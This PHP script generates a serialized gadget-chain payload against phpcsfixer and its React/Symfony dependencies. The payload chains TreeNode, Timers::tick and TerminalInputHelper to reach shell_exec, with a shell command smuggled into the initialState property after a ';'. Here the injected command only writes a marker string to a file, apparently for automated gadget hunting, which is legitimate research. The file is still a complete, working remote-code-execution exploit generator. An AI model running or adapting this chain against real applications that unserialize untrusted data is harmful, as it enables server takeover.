<?php
/**
 * PHP deserialization-chain payload generator
 * project: phpcsfixer  chain: rce-timers
 * chain: E1 → T3 `TreeNode → Timers::tick → call_user_func → S1 `shell_exec
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-timers.php > payload.ser
 */

namespace React\EventLoop {
#[\AllowDynamicProperties]
class ExtEventLoop {
    public $timerEvents;
    public $readEvents;
    public $writeEvents;
}
}

namespace Symfony\Component\Console\Helper {
#[\AllowDynamicProperties]
class TreeNode {
    public $children;
}

#[\AllowDynamicProperties]
class TerminalInputHelper {
    public $initialState;
    public $signalToKill;
    public $signalHandlers;
    public $targetSignals;
    public $withStty;
    public $isStdin;
}
}

namespace React\EventLoop\Timer {
#[\AllowDynamicProperties]
class Timers {
    public $time;
    public $timers;
    public $schedule;
    public $sorted;
    public $useHighResolution;
}

#[\AllowDynamicProperties]
class Timer {
    public $interval;
    public $callback;
    public $periodic;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('React\\EventLoop\\ExtEventLoop'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00React\\EventLoop\\ExtEventLoop\x00timerEvents", "\x00React\\EventLoop\\ExtEventLoop\x00readEvents", "\x00React\\EventLoop\\ExtEventLoop\x00writeEvents"];
$v2 = (new \ReflectionClass('Symfony\\Component\\Console\\Helper\\TreeNode'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00Symfony\\Component\\Console\\Helper\\TreeNode\x00children"];
$v5 = (new \ReflectionClass('React\\EventLoop\\Timer\\Timers'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00React\\EventLoop\\Timer\\Timers\x00time", "\x00React\\EventLoop\\Timer\\Timers\x00timers", "\x00React\\EventLoop\\Timer\\Timers\x00schedule", "\x00React\\EventLoop\\Timer\\Timers\x00sorted", "\x00React\\EventLoop\\Timer\\Timers\x00useHighResolution"];
setp($v5, "time", 0.0);
$v8 = (new \ReflectionClass('React\\EventLoop\\Timer\\Timer'))->newInstanceWithoutConstructor();
$v8->__props = ["\x00React\\EventLoop\\Timer\\Timer\x00interval", "\x00React\\EventLoop\\Timer\\Timer\x00callback", "\x00React\\EventLoop\\Timer\\Timer\x00periodic"];
setp($v8, "interval", 1.0E-6);
$v11 = (new \ReflectionClass('Symfony\\Component\\Console\\Helper\\TerminalInputHelper'))->newInstanceWithoutConstructor();
$v11->__props = ["\x00Symfony\\Component\\Console\\Helper\\TerminalInputHelper\x00initialState", "\x00Symfony\\Component\\Console\\Helper\\TerminalInputHelper\x00signalToKill", "\x00Symfony\\Component\\Console\\Helper\\TerminalInputHelper\x00signalHandlers", "\x00Symfony\\Component\\Console\\Helper\\TerminalInputHelper\x00targetSignals", "\x00Symfony\\Component\\Console\\Helper\\TerminalInputHelper\x00withStty", "\x00Symfony\\Component\\Console\\Helper\\TerminalInputHelper\x00isStdin"];
setp($v11, "initialState", "; printf HUNT_RCE_XP_RCE_TIMERS > /data/phpggc-hunt/projects/phpcsfixer/exh/out/rce-timers.txt ;");
setp($v11, "signalToKill", 0);
setp($v11, "signalHandlers", []);
setp($v11, "targetSignals", []);
setp($v11, "withStty", true);
setp($v11, "isStdin", false);
setp($v8, "callback", [0 => $v11, 1 => "finish"]);
setp($v8, "periodic", false);
setp($v5, "timers", [0 => $v8]);
setp($v5, "schedule", [0 => 0.0]);
setp($v5, "sorted", true);
setp($v5, "useHighResolution", false);
setp($v2, "children", [0 => [0 => $v5, 1 => "tick"]]);
setp($v1, "timerEvents", $v2);
setp($v1, "readEvents", []);
setp($v1, "writeEvents", []);

echo hunt_ws($v1);
}
